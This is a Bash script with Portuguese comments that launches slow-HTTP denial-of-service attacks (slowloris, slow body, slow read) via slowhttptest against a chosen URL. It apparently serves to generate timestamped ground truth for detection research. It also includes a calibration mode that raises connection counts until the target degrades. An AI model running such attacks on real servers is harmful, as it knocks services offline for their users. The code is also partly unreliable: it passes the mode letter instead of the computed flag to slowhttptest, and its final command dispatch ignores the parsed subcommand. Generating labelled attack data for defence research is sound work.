#!/usr/bin/env bash
# slowdos.sh — DoS slow-HTTP com ground truth em UTC (ms)
set -euo pipefail

TARGET="${TARGET:-}"
MODE="H"
CONNS="${CONNS:-120}"
RATE="${RATE:-20}"
INTERVAL="${INTERVAL:-10}"
DURATION="${DURATION:-120}"
GRACE="${GRACE:-20}"
SAMPLE_INTERVAL="${SAMPLE_INTERVAL:-1}"
PROBE_TIMEOUT="${PROBE_TIMEOUT:-5}"
LAT_THRESHOLD="${LAT_THRESHOLD:-5.0}"
BASELINE_SECS="${BASELINE_SECS:-20}"
RECOVERY_TIMEOUT="${RECOVERY_TIMEOUT:-90}"
FD_MIN="${FD_MIN:-2048}"
CMD="run"

usage() {
  cat <<'U'
uso: slowdos.sh [run|calibrate] -t URL [opções]

  -t, --target URL    alvo, ex. http://192.168.20.13/  (obrigatório)
  -m, --mode H|B|X    H=slowloris (padrão) | B=slow body | X=slow read
  -c, --conns N       conexões (padrão 120)
  -r, --rate N        conexões por segundo (padrão 20)
  -i, --interval N    intervalo de follow-up em s (padrão 10)
  -l, --duration N    duração máxima em s (padrão 120)
  -g, --grace N       segundos de ataque após o onset (padrão 20)
  -o, --outdir DIR    diretório de saída
  -h, --help          esta ajuda

Precedência: flag > variável de ambiente > padrão.
U
}

while [ $# -gt 0 ]; do
  case "$1" in
    run|calibrate) CMD="$1"; shift ;;
    -t|--target)   TARGET="${2:?falta a URL}"; shift 2 ;;
    -m|--mode)     MODE="${2:?falta o modo}"; shift 2 ;;
    -c|--conns)    CONNS="${2:?falta N}"; shift 2 ;;
    -r|--rate)     RATE="${2:?falta N}"; shift 2 ;;
    -i|--interval) INTERVAL="${2:?falta N}"; shift 2 ;;
    -l|--duration) DURATION="${2:?falta N}"; shift 2 ;;
    -g|--grace)    GRACE="${2:?falta N}"; shift 2 ;;
    -o|--outdir)   OUTDIR_ARG="${2:?falta DIR}"; shift 2 ;;
    -h|--help)     usage; exit 0 ;;
    *) echo "opção desconhecida: $1" >&2; usage; exit 1 ;;
  esac
done

case "$MODE" in
  H) MODE_FLAG="-H" ;;
  B) MODE_FLAG="-B" ;;
  X) MODE_FLAG="-X" ;;
  *) echo "modo inválido: $MODE (use H, B ou X)" >&2; exit 1 ;;
esac

[ -n "$TARGET" ] || { echo "falta o alvo: use -t URL" >&2; usage; exit 1; }
case "$TARGET" in http://*|https://*) ;; *) echo "a URL tem de começar por http:// ou https://" >&2; exit 1 ;; esac

STAMP="$(date -u +%Y%m%dT%H%M%SZ)"
OUTDIR="${OUTDIR:-./run_$STAMP}"
CSV="$OUTDIR/groundtruth.csv"
RAW="$OUTDIR/slowhttptest.log"
STATS="$OUTDIR/stats"

HOST=$(printf '%s' "$TARGET" | sed -E 's#^https?://##; s#/.*$##; s#:.*$##')
PORT=$(printf '%s' "$TARGET" | sed -nE 's#^https?://[^:/]+:([0-9]+).*#\1#p')
[ -n "${PORT:-}" ] || { case "$TARGET" in https://*) PORT=443 ;; *) PORT=80 ;; esac; }

ATTACK_PID=""; ONSET_MS=""; RECOVERED=0

cleanup() {
  if [ -n "$ATTACK_PID" ] && kill -0 "$ATTACK_PID" 2>/dev/null; then
    kill -TERM "$ATTACK_PID" 2>/dev/null || true
    wait "$ATTACK_PID" 2>/dev/null || true
  fi
}
trap cleanup EXIT INT TERM

log_ev() {
  printf '%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,%s\n' \
    "$1" "$2" "$(date -u +%s%3N)" "$(date -u +%Y-%m-%dT%H:%M:%S.%3NZ)" \
    "$(awk '{printf "%.3f", $1}' /proc/uptime)" \
    "$TARGET" "$SRC_IP" "$CONNS" "$RATE" "$MODE" \
    "${3:-}" "${4:-}" "${5:-}" "${6:-}" >> "$CSV"
}

probe() {
  local out
  out=$(curl -sS -o /dev/null -m "$PROBE_TIMEOUT" -w '%{http_code} %{time_total}' "$TARGET" 2>/dev/null) || out="000 ${PROBE_TIMEOUT}"
  printf '%s' "$out"
}

established() { ss -Htan state established "( sport = :$PORT )" 2>/dev/null | wc -l | tr -d ' '; }

preflight() {
  local missing=0
  for t in slowhttptest curl ss awk sha256sum; do
    command -v "$t" >/dev/null || { echo "falta: $t" >&2; missing=1; }
  done
  [ "$missing" -eq 0 ] || exit 1

  local hard; hard=$(ulimit -Hn)
  if [ "$hard" != "unlimited" ] && [ "$hard" -lt $((CONNS + 200)) ]; then
    echo "hard limit -n=$hard insuficiente" >&2; exit 1
  fi
  ulimit -n "$FD_MIN" 2>/dev/null || true

  SRC_IP=$(ip -4 route get "$HOST" 2>/dev/null | awk '{for(i=1;i<=NF;i++) if($i=="src"){print $(i+1); exit}}')
  [ -n "${SRC_IP:-}" ] || SRC_IP="desconhecido"

  local r; r=$(probe)
  case "$r" in 000*) echo "alvo inacessivel" >&2; exit 1 ;; esac
  echo "preflight ok | $TARGET porta $PORT src $SRC_IP"
}

init_csv() {
  mkdir -p "$OUTDIR"
  printf '%s\n' "event,phase,epoch_ms_utc,iso8601_utc,mono_offset_s,target,source_ip,connections,rate_per_s,mode,http_code,time_total_s,established_local,note" > "$CSV"
}

write_manifest() {
  {
    echo "# Run $STAMP"
    echo "- alvo: $TARGET porta $PORT"
    echo "- origem: $SRC_IP"
    echo "- modo $MODE | c $CONNS | r $RATE | i $INTERVAL | l $DURATION | grace $GRACE"
    echo "## Offset de clock"
    if command -v chronyc >/dev/null; then chronyc tracking 2>/dev/null | sed 's/^/    /'
    elif command -v ntpdate >/dev/null; then ntpdate -q "$HOST" 2>&1 | sed 's/^/    /'
    else timedatectl 2>/dev/null | sed 's/^/    /'; fi
    echo "## Integridade"
    sha256sum "$CSV" "$RAW" 2>/dev/null || true
  } > "$OUTDIR/README.md"
}

baseline() {
  log_ev baseline_start baseline "" "" "$(established)"
  local end=$(( $(date -u +%s) + BASELINE_SECS ))
  while [ "$(date -u +%s)" -lt "$end" ]; do
    local r; r=$(probe); log_ev sample baseline "${r%% *}" "${r##* }" "$(established)"; sleep "$SAMPLE_INTERVAL"
  done
  log_ev baseline_end baseline "" "" "$(established)"
}

sampler() {
  while :; do
    local r code lat est now
    r=$(probe); code=${r%% *}; lat=${r##* }; est=$(established)
    log_ev sample attack "$code" "$lat" "$est"
    if [ -z "$ONSET_MS" ]; then
      local hit=0
      case "$code" in 2??|3??) ;; *) hit=1 ;; esac
      awk -v a="$lat" -v b="$LAT_THRESHOLD" 'BEGIN{exit !(a+0>=b+0)}' && hit=1
      if [ "$hit" -eq 1 ]; then
        ONSET_MS=$(date -u +%s%3N); log_ev onset attack "$code" "$lat" "$est" "primeira degradacao"
      fi
    fi
    now=$(date -u +%s%3N)
    [ -n "$ONSET_MS" ] && [ $(( now - ONSET_MS )) -ge $(( GRACE * 1000 )) ] && return 0
    [ $(( now - ATTACK_T0 )) -ge $(( DURATION * 1000 )) ] && return 0
    sleep "$SAMPLE_INTERVAL"
  done
}

recovery() {
  local ok=0 end=$(( $(date -u +%s) + RECOVERY_TIMEOUT ))
  while [ "$(date -u +%s)" -lt "$end" ]; do
    local r; r=$(probe); log_ev sample recovery "${r%% *}" "${r##* }" "$(established)"
    case "${r%% *}" in 2??) ok=$((ok+1)) ;; *) ok=0 ;; esac
    [ "$ok" -ge 3 ] && { log_ev recovery_ok recovery "" "" "$(established)"; RECOVERED=1; return 0; }
    sleep "$SAMPLE_INTERVAL"
  done
  log_ev recovery_timeout recovery "" "" "$(established)"
}

run_attack() {
  init_csv; preflight; write_manifest; echo "saida: $OUTDIR"
  baseline
  ATTACK_T0=$(date -u +%s%3N)
  log_ev attack_start attack "" "" "$(established)"
  slowhttptest "$MODE" -c "$CONNS" -r "$RATE" -i "$INTERVAL" -l "$DURATION" \
    -p 2 -t GET -u "$TARGET" -x 24 -v 2 -g -o "$STATS" > "$RAW" 2>&1 &
  ATTACK_PID=$!
  sampler || true
  log_ev attack_end attack "" "" "$(established)"
  kill -TERM "$ATTACK_PID" 2>/dev/null || true; wait "$ATTACK_PID" 2>/dev/null || true; ATTACK_PID=""
  recovery; write_manifest
  echo "onset ${ONSET_MS:-nenhum} | recuperado $RECOVERED | csv $CSV"
}

calibrate() {
  for c in 40 60 90 120 180 240 360; do
    CONNS="$c"; echo "--- c=$c"
    slowhttptest -H -c "$c" -r 20 -i 10 -l 25 -p 1 -t GET -u "$TARGET" -x 24 >/dev/null 2>&1 &
    local pid=$! bad=0
    for _ in $(seq 1 20); do
      sleep 1; local r; r=$(probe)
      case "${r%% *}" in 2??|3??) ;; *) bad=1; break ;; esac
    done
    kill -TERM "$pid" 2>/dev/null || true; wait "$pid" 2>/dev/null || true
    if [ "$bad" -eq 1 ]; then
      echo "=> joelho em -c $c. Degradacao: $c / Queda: $(( c * 3 ))"; return 0
    fi
    sleep 5
  done
  echo "=> sem degradacao ate 360; suspeitar de proxy ou event-driven"
}

case "${1:-run}" in
  run) run_attack ;;
  calibrate) preflight; calibrate ;;
  *) echo "uso: $0 [run|calibrate]" >&2; exit 1 ;;
esac
